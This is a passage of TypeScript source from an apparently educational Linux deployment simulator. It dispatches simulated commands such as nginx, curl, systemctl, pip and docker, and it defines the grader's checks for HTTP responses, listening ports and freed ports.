  let focus = "terminal";
  let action = "chain";
  for (const part of parts) {
    const one = deployOne(part, state);
    lines.push(...one.lines);
    effect = one.effect;
    focus = one.focus;
    action = one.action;
    const failed = one.lines.some((l) => l.tone === "error");
    state.exitCode = failed ? 1 : 0;
    if (failed) break;
  }
  return result(state, lines, effect, focus, action);
}

function deployOne(command: string, state: ShellState): CommandResult {
  const home = deployHomeOf(state);
  // vim 的命令模式整行都是 vim 的语法：:%s|a|b| 里那个 | 是 :s 的分隔符，不是 shell 管道 ——
  // 先放行给 executeLinux，否则会被当成管道切成两段
  if (state.vimTarget && command.startsWith(":")) return executeLinux(command, state);
  // 重定向 / 管道要在动词派发之前处理：左边那条命令本身可能是部署动词（curl / ss / ps）
  const redirect = /^(.*?)\s(>>|>)\s*(\S+)$/.exec(command);
  if (redirect) return executeDeployRedirect(command, state);
  if (command.includes("|")) return executeDeployPipe(command, state);
  // 裸 & ：把命令丢到后台（真机是 bash 干的活）
  const bgMatch = /^(.*[^&])\s*&\s*$/.exec(command);
  const background = Boolean(bgMatch);
  let body = background ? bgMatch![1].trim() : command;
  // 2>&1 / 2>/dev/null 是「把错误流也接过来 / 丢掉」：对教学模拟没有影响，抹掉别让它变成参数
  body = body.replace(/\s*2>&1/g, " ").replace(/\s*2>\/dev\/null/g, " ").trim();
  const { cmd: afterSudo, isRoot } = deployStripSudo(body);
  let actual = afterSudo;
  let nohup = false;
  if (actual.startsWith("nohup ")) {
    nohup = true;
    actual = actual.slice(6).trim();
  }
  if (!actual) return executeLinux(command, state);
  const verb = actual.split(/\s+/)[0];

  const wrap = (res: CommandResult): CommandResult => {
    if (!background || !nohup) return res;
    return { ...res, lines: [{ text: "nohup: ignoring input and appending output to 'nohup.out'" }, ...res.lines] };
  };
  void home;

  // venv 里的工具是路径调用（.venv/bin/pip、.venv/bin/uvicorn），但行为跟全局命令一模一样：
  // 真机上这两个就是 pip / uvicorn，只是绑死在那套解释器上。
  // 判定用「动词里有斜杠」而不是「以 ./ 开头」—— 学生照文档敲的是 `.venv/bin/pip`，
  // 只认 ./ 的话这条会被当成不存在的命令
  if (verb.includes("/")) {
    const base = basename(verb);
    if (base === "pip" || base === "pip3") return runPython(state, `python3 -m pip ${argsOf(actual)}`, background);
    if (base === "python" || base === "python3") return runPython(state, `python3 ${argsOf(actual)}`, background);
    if (base === "uvicorn") return runUvicorn(state, actual, background);
    if (base === "node") return wrap(runNodeTool(state, `node ${argsOf(actual)}`, background));
    if (base === "npm" || base === "pnpm") return wrap(runNodeTool(state, `${base} ${argsOf(actual)}`, background));
    return runDeployBinary(state, actual, background, isRoot);
  }
  if (!DEPLOY_VERBS.has(verb)) return executeLinux(command, state);

  switch (verb) {
    case "nginx":
      return runNginx(state, actual, isRoot);
    case "curl":
    case "wget":
      return runCurl(state, actual);
    case "journalctl":
      return runJournalctl(state, actual);
    case "kill":
      return runKill(state, actual, isRoot);
    case "pkill":
    case "killall":
      return runPkill(state, actual, isRoot);
    case "systemctl":
      return runSystemctl(state, actual, isRoot);
    case "service":
      return runService(state, actual, isRoot);
    case "ps":
    case "top":
      return runPsLike(state, actual);
    case "hostname":
      return result(state, [{ text: serverNameOf(state) }], "看了主机名", "system", "hostname");
    case "which":
      return runWhich(state, actual);
    case "mvn":
      return runMaven(state, actual);
    case "go":
      return runGo(state, actual);
    case "java":
      return runJava(state, actual);
    case "python":
    case "python3":
      return runPython(state, actual, background);
    case "uvicorn":
      return runUvicorn(state, actual, background);
    case "pip":
    case "pip3":
      return runPython(state, `python3 -m pip ${argsOf(actual)}`, background);
    case "npm":
    case "pnpm":
    case "yarn":
    case "node":
      return wrap(runNodeTool(state, actual, background));
    case "pm2":
      return runPm2(state, actual);
    case "docker":
      return deployDocker(state, actual, background);
    case "unzip":
      return runUnzip(state, actual);
    default:
      return executeLinux(command, state);
  }
}

function argsOf(actual: string): string {
  const sp = actual.indexOf(" ");
  return sp < 0 ? "" : actual.slice(sp + 1);
}

/**
 * 部署实战的两条结果断言（judge-side）：
 *   http     —— 真的走一遍链路（谁在听 → 应用 / nginx → 静态文件或反代），看最终返回什么；
 *   listener —— 这个端口上真的有进程在听（ss -lntp 看得见的那种「在听」）。
 * 交给判题层用，所以它跟谁来敲命令、怎么敲的完全无关。
 */
export function deployOutcomeSatisfied(outcome: StepOutcome, state: ShellState): boolean {
  if (outcome.kind === "http") {
    const port = outcome.port ?? 80;
    const res = deployRequest(state, port, outcome.path || "/", "localhost");
    if ("refused" in res) return false;
    if (outcome.status != null && res.status !== outcome.status) return false;
    if (outcome.contains?.length && !outcome.contains.every((c) => res.body.includes(c))) return false;
    return true;
  }
  if (outcome.kind === "listener") {
    const found = (state.listeners || []).find((l) => l.port === outcome.port);
    if (!found) return false;
    if (outcome.process && !found.process.includes(outcome.process)) return false;
    return true;
  }
  // 端口空出来了：谁都不在这上面听（清掉占坑进程以后才能起自己的服务）
  if (outcome.kind === "port-free") {
    return !(state.listeners || []).some((l) => l.port === outcome.port);
  }
  return false;
}
